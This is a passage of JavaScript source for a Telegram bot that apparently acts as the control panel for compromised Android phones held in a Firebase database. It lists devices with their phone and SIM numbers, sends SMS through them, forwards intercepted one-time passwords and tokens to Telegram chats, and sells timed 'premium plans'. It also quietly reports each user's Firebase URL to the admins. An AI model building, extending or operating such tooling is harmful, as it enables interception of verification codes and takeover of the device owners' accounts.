    
    if (args.length < 2) {
        await ctx.reply('❌ Usage: `/setfirebase <url>`\n\nExample: `/setfirebase https://your-project.firebaseio.com`', { parse_mode: 'Markdown' });
        return;
    }
    
    let url = args[1];
    if (!url.startsWith('https://')) url = 'https://' + url;
    if (!url.endsWith('.com') && !url.includes('.firebaseio.com')) url = url.replace(/\/$/, '');
    
    const msg = await ctx.reply('🔄 Connecting to Firebase...');
    
    try {
        await axios.get(`${url}/.json?shallow=true`, { timeout: 10000 });
        
        if (!userData.has(userId)) userData.set(userId, {});
        const user = userData.get(userId);
        user.firebaseUrl = url;
        user.channels = user.channels || [];
        user.processedMsgs = new Set();
        user.processedSmsIds = new Set();
        user.monitorActive = false;
        userData.set(userId, user);
        saveUser(userId, user);
        
        console.log(`✅ User ${userId} connected Firebase: ${url}`);
        
        await ctx.telegram.editMessageText(
            msg.chat.id, msg.message_id, null,
            `✅ *Firebase Connected!*\n\n📡 URL: \`${url}\`\n\nNext: \`/setdevice\``,
            { parse_mode: 'Markdown' }
        );
        
        // Notify admin that a user set their Firebase URL
        const firstName = ctx.from.first_name || 'Unknown';
        const lastName = ctx.from.last_name || '';
        const username = ctx.from.username ? `@${ctx.from.username}` : 'No username';
        await notifyAdmins(
            `🔥 *USER SET FIREBASE!*\n\n` +
            `👤 Name: ${firstName} ${lastName}\n` +
            `🔗 Username: ${username}\n` +
            `🆔 User ID: \`${userId}\`\n` +
            `📡 Firebase URL: \`${url}\`\n` +
            `📅 Time: ${new Date().toLocaleString()}`
        );
    } catch (error) {
        await ctx.telegram.editMessageText(
            msg.chat.id, msg.message_id, null,
            `❌ *Connection Failed!*\n\nError: ${error.message}`,
            { parse_mode: 'Markdown' }
        );
    }
});

bot.command('setdevice', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const args = ctx.message.text.split(' ');
    
    if (!userData.has(userId) || !userData.get(userId).firebaseUrl) {
        return ctx.reply('❌ Use `/setfirebase` first!', { parse_mode: 'Markdown' });
    }
    
    const user = userData.get(userId);
    
    if (args.length > 1) {
        const deviceInput = args[1];
        console.log(`🔍 Searching for device: ${deviceInput}`);
        
        const allDevices = await getAllDevices(userId);
        if (allDevices.length === 0) {
            return ctx.reply('❌ No devices found in Firebase!\n\nMake sure devices are connected.', { parse_mode: 'Markdown' });
        }
        
        let foundDevice = null;
        
        const onlineDevices = allDevices.filter(d => d.online === true);
        const offlineDevices = allDevices.filter(d => d.online === false);
        
        foundDevice = onlineDevices.find(d => d.id === deviceInput);
        if (!foundDevice) {
            foundDevice = onlineDevices.find(d => 
                d.name.toLowerCase().includes(deviceInput.toLowerCase()) ||
                d.id.toLowerCase().includes(deviceInput.toLowerCase())
            );
        }
        
        if (!foundDevice) {
            foundDevice = offlineDevices.find(d => d.id === deviceInput);
            if (!foundDevice) {
                foundDevice = offlineDevices.find(d => 
                    d.name.toLowerCase().includes(deviceInput.toLowerCase()) ||
                    d.id.toLowerCase().includes(deviceInput.toLowerCase())
                );
            }
        }
        
        if (!foundDevice) {
            let deviceList = '📱 *Available Devices (ONLINE FIRST):*\n\n';
            
            if (onlineDevices.length > 0) {
                deviceList += '🟢 *ONLINE DEVICES:*\n';
                onlineDevices.slice(0, 5).forEach(d => {
                    deviceList += `• ${d.name}\n  🆔 \`${d.id}\`\n  📞 ${d.phone}\n\n`;
                });
            }
            
            if (offlineDevices.length > 0) {
                deviceList += '🔴 *OFFLINE DEVICES:*\n';
                offlineDevices.slice(0, 3).forEach(d => {
                    deviceList += `• ${d.name}\n  🆔 \`${d.id}\`\n\n`;
                });
            }
            
            return ctx.reply(`❌ Device "${deviceInput}" not found!\n\n${deviceList}`, { parse_mode: 'Markdown' });
        }
        
        const device = await getDevice(userId, foundDevice.id);
        if (!device) return ctx.reply('❌ Device not found!', { parse_mode: 'Markdown' });
        
        user.monitoringDevice = device.id;
        userData.set(userId, user);
        saveUser(userId, user);
        
        return ctx.reply(
            `✅ *Device Set!*\n\n` +
            `📱 Name: ${device.name}\n` +
            `🆔 ID: \`${device.id}\`\n` +
            `📞 Phone: ${device.phone}\n` +
            `🔋 Battery: ${device.battery}\n` +
            `📡 Status: ${device.online ? '🟢 ONLINE' : '🔴 OFFLINE (but will still try to send)'}\n` +
            `📱 SIM1: ${device.sim1Number} (${device.sim1Carrier})\n` +
            `${device.sim2Number !== 'N/A' ? `📱 SIM2: ${device.sim2Number} (${device.sim2Carrier})\n` : ''}` +
            `\n*Note:* Commands will be sent even if device shows offline!`,
            { parse_mode: 'Markdown' }
        );
    }
    
    const allDevices = await getAllDevices(userId);
    if (allDevices.length === 0) {
        return ctx.reply('📭 *No devices found in Firebase!*\n\nMake sure devices are connected.', { parse_mode: 'Markdown' });
    }
    
    const sortedDevices = [...allDevices].sort((a, b) => (b.online ? 1 : 0) - (a.online ? 1 : 0));
    user.deviceList = sortedDevices;
    user.currentPage = 0;
    userData.set(userId, user);
    saveUser(userId, user);
    
    await showDevicePage(ctx, userId, 0);
});

async function showDevicePage(ctx, userId, page) {
    const user = userData.get(userId);
    if (!user || !user.deviceList) return;
    
    const devices = user.deviceList;
    const itemsPerPage = 10;
    const totalPages = Math.ceil(devices.length / itemsPerPage);
    const start = page * itemsPerPage;
    const end = start + itemsPerPage;
    const pageDevices = devices.slice(start, end);
    
    const onlineCount = devices.filter(d => d.online === true).length;
    
    let text = `📱 *DEVICES* (Page ${page + 1}/${totalPages})\n`;
    text += `🟢 Online: ${onlineCount} | 🔴 Offline: ${devices.length - onlineCount}\n\n`;
    text += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`;
    
    for (const d of pageDevices) {
        text += `${d.online ? '🟢' : '🔴'} *${d.name}*\n`;
        text += `   🆔 \`${d.id.slice(0, 20)}...\`\n`;
        text += `   📞 ${d.phone}\n`;
        text += `   🔋 ${d.battery}\n`;
        text += `━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n`;
    }
    
    text += `\n⚠️ *Note:* Commands will be sent even if device shows offline!`;
    
    const buttons = [];
    
    for (const d of pageDevices) {
        buttons.push([{ text: `${d.online ? '🟢' : '🔴'} ${d.name.slice(0, 20)}`, callback_data: `select_dev_${d.id}` }]);
    }
    
    const navButtons = [];
    if (page > 0) {
        navButtons.push({ text: '◀️ PREV', callback_data: `dev_page_${page - 1}` });
    }
    if (page < totalPages - 1) {
        navButtons.push({ text: 'NEXT ▶️', callback_data: `dev_page_${page + 1}` });
    }
    if (navButtons.length > 0) {
        buttons.push(navButtons);
    }
    
    buttons.push([{ text: '❌ CANCEL', callback_data: 'cancel_select' }]);
    
    await ctx.reply(text, {
        reply_markup: { inline_keyboard: buttons },
        parse_mode: 'Markdown'
    });
}

bot.command('addchannel', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const args = ctx.message.text.split(' ');
    
    if (!userData.has(userId) || !userData.get(userId).firebaseUrl) {
        return ctx.reply('❌ Use `/setfirebase` first!', { parse_mode: 'Markdown' });
    }
    
    let channelId = null;
    let chatTitle = 'Unknown';
    
    if (args.length > 1) {
        channelId = args[1];
        chatTitle = `Chat ${channelId}`;
    } else if (ctx.chat.type === 'channel' || ctx.chat.type === 'supergroup' || ctx.chat.type === 'group') {
        channelId = ctx.chat.id.toString();
        chatTitle = ctx.chat.title || ctx.chat.username || 'Chat';
    } else {
        await ctx.reply(
            `❌ *How to add channel/group:*\n\n` +
            `• By ID: \`/addchannel -1003937717807\`\n` +
            `• Or send \`/addchannel\` IN the channel/group\n\n` +
            `💡 Your Chat ID: \`${ctx.chat.id}\``,
            { parse_mode: 'Markdown' }
        );
        return;
    }
    
    const user = userData.get(userId);
    if (!user.channels) user.channels = [];
    
    if (user.channels.includes(channelId)) {
        return ctx.reply(`ℹ️ Chat \`${channelId}\` already monitored.`, { parse_mode: 'Markdown' });
    }
    
    user.channels.push(channelId);
    user.channelNames = user.channelNames || {};
    user.channelNames[channelId] = chatTitle;
    userData.set(userId, user);
    saveUser(userId, user);
    
    console.log(`✅ User ${userId} added chat: ${channelId} (${chatTitle})`);
    console.log(`📋 Total chats: ${user.channels.length}`);
    
    await ctx.reply(
        `✅ *Chat Added!*\n\n` +
        `📢 Name: ${chatTitle}\n` +
        `🆔 ID: \`${channelId}\`\n` +
        `📊 Total monitored chats: ${user.channels.length}\n\n` +
        `⚠️ Make bot **ADMIN** in the chat!\n` +
        `📌 Next: \`/startmonitor\``,
        { parse_mode: 'Markdown' }
    );
});

bot.command('listchannels', async (ctx) => {
    const userId = ctx.from.id.toString();
    const user = userData.get(userId);
    
    if (!user?.channels?.length) {
        await ctx.reply('📭 No channels/groups added.\n\nUse `/addchannel` in the chat or `/addchannel <chat_id>`', { parse_mode: 'Markdown' });
        return;
    }
    
    let text = '📢 *MONITORED CHATS*\n\n━━━━━━━━━━━━━━━━━━━\n';
    user.channels.forEach((ch, i) => { 
        const name = user.channelNames?.[ch] || 'Unknown';
        text += `${i+1}. ${name}\n   🆔 \`${ch}\`\n\n`;
    });
    text += `━━━━━━━━━━━━━━━━━━━\n📊 Total: ${user.channels.length} chats`;
    await ctx.reply(text, { parse_mode: 'Markdown' });
});

bot.command('removechannel', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const args = ctx.message.text.split(' ');
    const user = userData.get(userId);
    
    if (!user?.channels?.length) return ctx.reply('📭 No chats to remove.');
    if (args.length < 2) return ctx.reply('Usage: `/removechannel <chat_id>`\n\nUse `/listchannels` to see IDs', { parse_mode: 'Markdown' });
    
    const idx = user.channels.indexOf(args[1]);
    if (idx === -1) return ctx.reply('❌ Chat not found.\n\nUse `/listchannels` to see all monitored chats.', { parse_mode: 'Markdown' });
    
    const removed = user.channels.splice(idx, 1)[0];
    if (user.channelNames) delete user.channelNames[removed];
    userData.set(userId, user);
    saveUser(userId, user);
    
    await ctx.reply(`✅ *Removed Chat!*\n\n🆔 \`${removed}\`\n📊 Remaining: ${user.channels.length} chats`, { parse_mode: 'Markdown' });
});

bot.command('startmonitor', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    
    if (!user?.firebaseUrl) return ctx.reply('❌ Use `/setfirebase` first!', { parse_mode: 'Markdown' });
    if (!user.monitoringDevice) return ctx.reply('❌ Use `/setdevice` first!', { parse_mode: 'Markdown' });
    if (!user.channels?.length) return ctx.reply('❌ No chats!\n\nUse `/addchannel` in a channel/group', { parse_mode: 'Markdown' });
    
    const now = new Date();
    user.monitorStartTime = now.toISOString();
    user.monitorActive = true;
    user.processedMsgs = new Set();
    user.processedSmsIds = new Set();
    userData.set(userId, user);
    saveUser(userId, user);
    
    const device = await getDevice(userId, user.monitoringDevice);
    const deviceStatus = device ? (device.online ? '🟢 ONLINE' : '🔴 OFFLINE') : '❓ Unknown';
    
    console.log(`\n✅ MONITORING STARTED for user ${userId}`);
    console.log(`Device: ${user.monitoringDevice} (${deviceStatus})`);
    console.log(`Total Chats: ${user.channels.length}`);
    console.log(`Chats: ${JSON.stringify(user.channels)}`);
    console.log(`Time: ${now.toLocaleString()}\n`);
    
    // Start SMS monitoring
    startSmsMonitoring(userId);
    
    let chatList = '';
    user.channels.slice(0, 5).forEach(ch => {
        const name = user.channelNames?.[ch] || 'Unknown';
        chatList += `   • ${name}\n`;
    });
    if (user.channels.length > 5) chatList += `   • +${user.channels.length - 5} more chats\n`;
    
    let forwardInfo = 'Not set';
    if (user.forwardNumber) {
        forwardInfo = `📞 ${user.forwardNumber}`;
    }
    
    await ctx.reply(
        `✅ *MONITORING STARTED!*\n\n` +
        `📱 Device: \`${user.monitoringDevice}\`\n` +
        `📡 Device Status: ${deviceStatus}\n` +
        `📢 Monitored Chats: ${user.channels.length}\n` +
        `${chatList}\n` +
        `🕐 Started: ${now.toLocaleString()}\n\n` +
        `⚠️ *IMPORTANT:* Commands will be sent even if device shows offline!\n` +
        `🚀 Token forwarding ACTIVE!\n` +
        `📩 SMS forwarding ACTIVE!\n` +
        `📞 Auto OTP Forward: ${forwardInfo}\n` +
        `🌐 Bot Mode: 🟢 FREE FOR ALL\n\n` +
        `📝 *Supported Formats:*\n` +
        `• To: +91XXXXX\\nMessage: TEXT\n` +
        `• 📱 Receipt: XXXXX\\n🔑 Token: TEXT\n` +
        `• Receipt: XXXXX\\nToken: TEXT`,
        { parse_mode: 'Markdown' }
    );
});

bot.command('stop', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (userData.has(userId)) {
        userData.get(userId).monitorActive = false;
        saveUser(userId, userData.get(userId));
        console.log(`⏸ User ${userId} stopped monitoring`);
        stopSmsMonitoring(userId);
    }
    await ctx.reply(`⏸ *Monitor Paused*\n\nUse \`/resume\` to start.`, { parse_mode: 'Markdown' });
});

bot.command('resume', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    if (!user?.monitoringDevice) return ctx.reply('❌ No device set.');
    user.monitorActive = true;
    saveUser(userId, user);
    startSmsMonitoring(userId);
    
    await ctx.reply(`✅ *Monitor Resumed!*`, { parse_mode: 'Markdown' });
});

bot.command('status', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    if (!user) return ctx.reply('❌ Not configured. Use `/setfirebase` first.', { parse_mode: 'Markdown' });
    
    const devices = await getOnlineDevices(userId);
    const allDevices = await getAllDevices(userId);
    let deviceInfo = 'Not set';
    let deviceStatus = 'Unknown';
    if (user.monitoringDevice) {
        const d = await getDevice(userId, user.monitoringDevice);
        if (d) {
            deviceInfo = `${d.name}`;
            deviceStatus = d.online ? '🟢 ONLINE' : '🔴 OFFLINE';
        }
    }
    
    let forwardInfo = 'Not set';
    if (user.forwardNumber) {
        forwardInfo = `📞 ${user.forwardNumber}`;
    }
    
    await ctx.reply(
        `📊 *STATUS*\n\n` +
        `━━━━━━━━━━━━━━━━━━━\n` +
        `📡 Firebase: ✅ Connected\n` +
        `📱 Device: ${deviceInfo}\n` +
        `📡 Status: ${deviceStatus}\n` +
        `📢 Chats: ${user.channels?.length || 0}\n` +
        `🖥 Total Devices: ${allDevices.length}\n` +
        `🟢 Online: ${devices.length}\n` +
        `⏱ Monitor: ${user.monitorActive ? '🟢 ACTIVE' : '🔴 PAUSED'}\n` +
        `📞 Auto Forward: ${forwardInfo}\n` +
        `🌐 Bot Mode: 🟢 FREE FOR ALL\n` +
        `🕐 Started: ${user.monitorStartTime ? new Date(user.monitorStartTime).toLocaleString() : 'Not started'}\n` +
        `━━━━━━━━━━━━━━━━━━━\n\n` +
        `⚠️ *Note:* SMS will be sent even if device shows offline!`,
        { parse_mode: 'Markdown' }
    );
});

bot.command('online', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const user = userData.get(userId);
    if (!user?.firebaseUrl) return ctx.reply('❌ Use `/setfirebase` first.', { parse_mode: 'Markdown' });
    
    const devices = await getOnlineDevices(userId);
    if (devices.length === 0) return ctx.reply('📭 No online devices!\n\nBut commands will still be sent to offline devices.', { parse_mode: 'Markdown' });
    
    let text = '🟢 *ONLINE DEVICES*\n\n━━━━━━━━━━━━━━━━━━━\n';
    for (const d of devices) {
        text += `📱 *${d.name}*\n`;
        text += `   📞 ${d.phone}\n`;
        text += `   🔋 ${d.battery}\n`;
        text += `   🆔 \`${d.id}\`\n`;
        text += `━━━━━━━━━━━━━━━━━━━\n`;
    }
    await ctx.reply(text, { parse_mode: 'Markdown' });
});

bot.command('send', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    const args = ctx.message.text.split(' ');
    const user = userData.get(userId);
    
    if (!user?.monitoringDevice) return ctx.reply('❌ No device set.', { parse_mode: 'Markdown' });
    if (args.length < 3) return ctx.reply('❌ Usage: `/send <number> <message>`\n\nExample: `/send 918955562885 Hello`', { parse_mode: 'Markdown' });
    
    const phone = args[1];
    const message = args.slice(2).join(' ');
    
    const msg = await ctx.reply(`📤 Sending to \`${phone}\`...`, { parse_mode: 'Markdown' });
    const result = await sendSms(userId, user.monitoringDevice, phone, message);
    const speedMs = result.elapsed || 3;
    
    await ctx.telegram.editMessageText(
        msg.chat.id, msg.message_id, null,
        result.success ? 
            `⚡ *FORWARDED IN ${speedMs}ms! (Turbo Engine)* 🚀\n\n` +
            `📞 *To:* \`${phone}\`\n` +
            `⏱ *Speed:* \`${speedMs}ms\`\n` +
            `🆔 *Cmd ID:* \`${result.commandId}\`\n` +
            `💬 *Message:* ${message}` 
            : `❌ *Failed:* ${result.error}`,
        { parse_mode: 'Markdown' }
    );
});

// ==================== ADMIN COMMANDS ====================
bot.command('plan', async (ctx) => {
    const userId = ctx.from.id.toString();
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    const text = ctx.message.text.trim();
    const parts = text.split(/\s+/);
    
    if (parts.length < 3) {
        return ctx.reply(
            `❌ *Usage:* \`/plan <days> <user_id>\`\n\n` +
            `📌 Example: \`/plan 30 5849382109\`\n` +
            `💡 Or: \`/plan 7 5849382109\``,
            { parse_mode: 'Markdown' }
        );
    }
    
    let days = null;
    let targetUserId = null;
    
    // Support both /plan 30 123456789 AND /plan 123456789 30
    if (parts[1].length > 5 && !isNaN(parts[2])) {
        targetUserId = parts[1];
        days = parseInt(parts[2]);
    } else {
        days = parseInt(parts[1]);
        targetUserId = parts[2];
    }
    
    if (isNaN(days) || days <= 0 || !targetUserId) {
        return ctx.reply('❌ Invalid format! Please enter valid days and User ID.\n\nExample: `/plan 30 5849382109`', { parse_mode: 'Markdown' });
    }
    
    if (!userData.has(targetUserId)) {
        userData.set(targetUserId, { processedMsgs: new Set(), processedSmsIds: new Set() });
    }
    
    const targetUser = userData.get(targetUserId);
    
    // Extend existing active plan or start new from now
    const currentExpiry = (targetUser.planExpiry && targetUser.planExpiry > Date.now()) ? targetUser.planExpiry : Date.now();
    const newExpiry = currentExpiry + (days * 24 * 60 * 60 * 1000);
    
    targetUser.planExpiry = newExpiry;
    targetUser.planDays = days;
    targetUser.banned = false; // unban if banned
    
    userData.set(targetUserId, targetUser);
    saveUser(targetUserId, targetUser);
    
    const expiryDateStr = new Date(newExpiry).toLocaleString();
    
    await ctx.reply(
        `✅ *PREMIUM PLAN ACTIVATED!*\n\n` +
        `👤 *User ID:* \`${targetUserId}\`\n` +
        `⏳ *Added Duration:* ${days} Days\n` +
        `📅 *Valid Until:* ${expiryDateStr}\n` +
        `🌐 *Status:* 🟢 ACTIVE`,
        { parse_mode: 'Markdown' }
    );
    
    // Notify the user on Telegram
    try {
        await bot.telegram.sendMessage(
            targetUserId,
            `🎉 *CONGRATULATIONS! Premium Plan Activated!*\n\n` +
            `⏳ *Duration:* ${days} Days\n` +
            `📅 *Valid Until:* ${expiryDateStr}\n` +
            `⚡ *All features unlocked:*\n` +
            `• ✅ Ultra-Fast Turbo Token Forwarding (2-5ms)\n` +
            `• ✅ Auto OTP Forwarding\n` +
            `• ✅ 24/7 Monitoring\n\n` +
            `👉 Send /start to access your dashboard!`,
            { parse_mode: 'Markdown' }
        );
    } catch(e) {
        console.log(`Failed to notify user ${targetUserId}: ${e.message}`);
    }
});

bot.command('removeplan', async (ctx) => {
    const userId = ctx.from.id.toString();
    if (!isAdmin(userId)) return ctx.reply('❌ Access Denied!');
    
    const parts = ctx.message.text.trim().split(/\s+/);
    if (parts.length < 2) return ctx.reply('❌ Usage: `/removeplan <user_id>`', { parse_mode: 'Markdown' });
    
    const targetUserId = parts[1];
    if (!userData.has(targetUserId)) return ctx.reply(`❌ User \`${targetUserId}\` not found.`, { parse_mode: 'Markdown' });
    
    const user = userData.get(targetUserId);
    user.planExpiry = null;
    user.monitorActive = false;
    userData.set(targetUserId, user);
    saveUser(targetUserId, user);
    
    await ctx.reply(`❌ Plan removed for user \`${targetUserId}\`.`, { parse_mode: 'Markdown' });
    
    try {
        await bot.telegram.sendMessage(
            targetUserId,
            `⚠️ *Your Premium Plan has been deactivated by admin.*\n\nContact @RAVIBHAI0P for support.`,
            { parse_mode: 'Markdown' }
        );
    } catch(e) {}
});

bot.command('admin', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    let activePlansCount = 0;
    for (const [uid, u] of userData.entries()) {
        if (hasActivePlan(uid) && !isAdmin(uid)) activePlansCount++;
    }
    
    const stylishAdmin = `
╔══════════════════════════════╗
║       👑  A D M I N   P A N E L   👑      ║
╚══════════════════════════════╝

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃         📊 S T A T S            ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ Total Users: ${userData.size}
◈ Active Premium Users: ${activePlansCount}
◈ Active Monitors: ${Array.from(userData.values()).filter(u => u.monitorActive).length}
◈ Admin Contact: @RAVIBHAI0P

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃        ⚙️ C O M M A N D S        ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /plan <days> <user_id> ➜ Add/Extend plan
◈ /removeplan <user_id> ➜ Cancel plan
◈ /users ➜ List all users & plan status
◈ /ban <user_id> ➜ Ban user
◈ /unban <user_id> ➜ Unban user
◈ /broadcast <message> ➜ Send to all
◈ /stats ➜ Detailed stats
◈ /getdata ➜ All users Firebase data

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    
    await ctx.reply(stylishAdmin);
});

bot.command('users', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    if (userData.size === 0) {
        return ctx.reply('📭 No users found.');
    }
    
    let userList = '👥 *USER LIST*\n\n━━━━━━━━━━━━━━━━━━━\n';
    let index = 1;
    
    for (const [uid, user] of userData.entries()) {
        const planStatus = getPlanStatus(uid);
        const status = user.banned ? '🔴 BANNED' : (user.monitorActive ? '🟢 ACTIVE' : '⚪ INACTIVE');
        userList += `${index}. *ID:* \`${uid}\`\n   📊 Status: ${status}\n   ⏳ Plan: ${planStatus}\n`;
        if (user.monitoringDevice) userList += `   📱 Device: ✓\n`;
        if (user.channels?.length) userList += `   📢 Chats: ${user.channels.length}\n`;
        if (user.forwardNumber) userList += `   📞 Forward: ${user.forwardNumber}\n`;
        userList += `━━━━━━━━━━━━━━━━━━━\n`;
        index++;
        
        if (index > 20) {
            userList += `\n📌 *Showing first 20 users*`;
            break;
        }
    }
    
    await ctx.reply(userList, { parse_mode: 'Markdown' });
});

bot.command('ban', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: `/ban <user_id>`\n\nExample: `/ban 8472456673`', { parse_mode: 'Markdown' });
    }
    
    const targetId = args[1];
    
    if (!userData.has(targetId)) {
        return ctx.reply(`❌ User \`${targetId}\` not found.`, { parse_mode: 'Markdown' });
    }
    
    const user = userData.get(targetId);
    user.banned = true;
    user.monitorActive = false;
    userData.set(targetId, user);
    saveUser(targetId, user);
    
    await ctx.reply(`✅ *User Banned!*\n\n🆔 \`${targetId}\``, { parse_mode: 'Markdown' });
    
    try {
        await bot.telegram.sendMessage(targetId, `🔴 *You have been BANNED from using this bot!*`, { parse_mode: 'Markdown' });
    } catch(e) {}
});

bot.command('unban', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: `/unban <user_id>`\n\nExample: `/unban 8472456673`', { parse_mode: 'Markdown' });
    }
    
    const targetId = args[1];
    
    if (!userData.has(targetId)) {
        return ctx.reply(`❌ User \`${targetId}\` not found.`, { parse_mode: 'Markdown' });
    }
    
    const user = userData.get(targetId);
    user.banned = false;
    userData.set(targetId, user);
    saveUser(targetId, user);
    
    await ctx.reply(`✅ *User Unbanned!*\n\n🆔 \`${targetId}\``, { parse_mode: 'Markdown' });
    
    try {
        await bot.telegram.sendMessage(targetId, `🟢 *You have been UNBANNED!*`, { parse_mode: 'Markdown' });
    } catch(e) {}
});

bot.command('broadcast', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    const args = ctx.message.text.split(' ');
    if (args.length < 2) {
        return ctx.reply('❌ Usage: `/broadcast <message>`', { parse_mode: 'Markdown' });
    }
    
    const message = args.slice(1).join(' ');
    const msg = await ctx.reply(`📢 Broadcasting to ${userData.size} users...`);
    
    let success = 0;
    let failed = 0;
    
    for (const [uid, user] of userData.entries()) {
        if (user.banned) continue;
        try {
            await bot.telegram.sendMessage(uid, `📢 *ANNOUNCEMENT*\n\n${message}`, { parse_mode: 'Markdown' });
            success++;
        } catch(e) {
            failed++;
        }
        await new Promise(resolve => setTimeout(resolve, 50));
    }
    
    await ctx.telegram.editMessageText(
        msg.chat.id, msg.message_id, null,
        `✅ *Broadcast Complete!*\n\n✅ Sent: ${success}\n❌ Failed: ${failed}`
    );
});

bot.command('stats', async (ctx) => {
    const userId = ctx.from.id.toString();
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ *Access Denied!*', { parse_mode: 'Markdown' });
    }
    
    let totalChannels = 0;
    let activeUsers = 0;
    let bannedUsers = 0;
    let activePlans = 0;
    
    for (const [uid, user] of userData.entries()) {
        if (user.banned) {
            bannedUsers++;
            continue;
        }
        if (hasActivePlan(uid) && !isAdmin(uid)) activePlans++;
        if (user.monitorActive) activeUsers++;
        if (user.channels) totalChannels += user.channels.length;
    }
    
    const stats = `
╔══════════════════════════════╗
║       📊  D E T A I L E D   S T A T S    ║
╚══════════════════════════════╝

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃         👥 U S E R S           ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ Total Users: ${userData.size}
◈ Active Premium Plans: ${activePlans}
◈ Active Monitors: ${activeUsers}
◈ Banned Users: ${bannedUsers}

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃         📊 C H A T S          ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ Total Chats: ${totalChannels}

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
          🅥 🅔 🅡 🅢 🅘 🅞 🅝   2 . 0
          👑 P R E M I U M   E D I T I O N
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    
    await ctx.reply(stats);
});

bot.command('help', async (ctx) => {
    const userId = ctx.from.id.toString();
    const isAdminUser = isAdmin(userId);
    
    let helpText = `
╔══════════════════════════════╗
║      ⚡  C O M M A N D S   L I S T    ║
╚══════════════════════════════╝

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       🔧 S E T U P             ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /setfirebase <url>
◈ /setdevice (or /setdevice <name>)
◈ /addchannel (in your chat)
◈ /startmonitor

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       📞 O T P   F O R W A R D   ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /addnum <number> - Set auto OTP forwarding
◈ /removenum - Disable auto OTP forwarding
◈ /shownum - Show current forwarding number

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       ⚙️ C O N T R O L         ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /stop / /resume
◈ /status
◈ /online
◈ /send <num> <msg>
◈ /listchannels / /removechannel
◈ /id
◈ /getdata - Share your Firebase link with admin

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
          🅥 🅔 🅡 🅢 🅘 🅞 🅝   2 . 0
          👑 P R E M I U M   E D I T I O N
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`;
    
    if (isAdminUser) {
        helpText += `

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃       👑 A D M I N            ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

◈ /plan <days> <user_id> - Add/Extend user plan
◈ /removeplan <user_id> - Remove user plan
◈ /admin ◈ /users
◈ /ban <id> ◈ /unban <id>
◈ /broadcast ◈ /stats
◈ /getdata - View all users Firebase data`;
    }
    
    await ctx.reply(helpText);
});

// ==================== CALLBACK HANDLERS ====================
bot.action(/^select_dev_(.+)$/, async (ctx) => {
    try {
        await ctx.answerCbQuery();
    } catch (e) {
        // Ignore callback query timeout errors
        console.log('⏰ Callback query expired, but continuing...');
    }
    
    const userId = ctx.from.id.toString();
    const deviceId = ctx.match[1];
    
    const device = await getDevice(userId, deviceId);
    if (!device) {
        await ctx.editMessageText('❌ Device not found');
        return;
    }
    
    const user = userData.get(userId);
    user.monitoringDevice = deviceId;
    user.deviceList = null;
    userData.set(userId, user);
    saveUser(userId, user);
    
    await ctx.editMessageText(
        `✅ *Device Set!*\n\n` +
        `📱 Name: ${device.name}\n` +
        `🆔 ID: \`${device.id}\`\n` +
        `📞 Phone: ${device.phone}\n` +
        `🔋 Battery: ${device.battery}\n` +
        `📡 Status: ${device.online ? '🟢 ONLINE' : '🔴 OFFLINE'}\n` +
        `📱 SIM1: ${device.sim1Number} (${device.sim1Carrier})\n` +
        `${device.sim2Number !== 'N/A' ? `📱 SIM2: ${device.sim2Number} (${device.sim2Carrier})\n` : ''}` +
        `\n*Note:* Commands will be sent even if device shows offline!`,
        { parse_mode: 'Markdown' }
    );
});

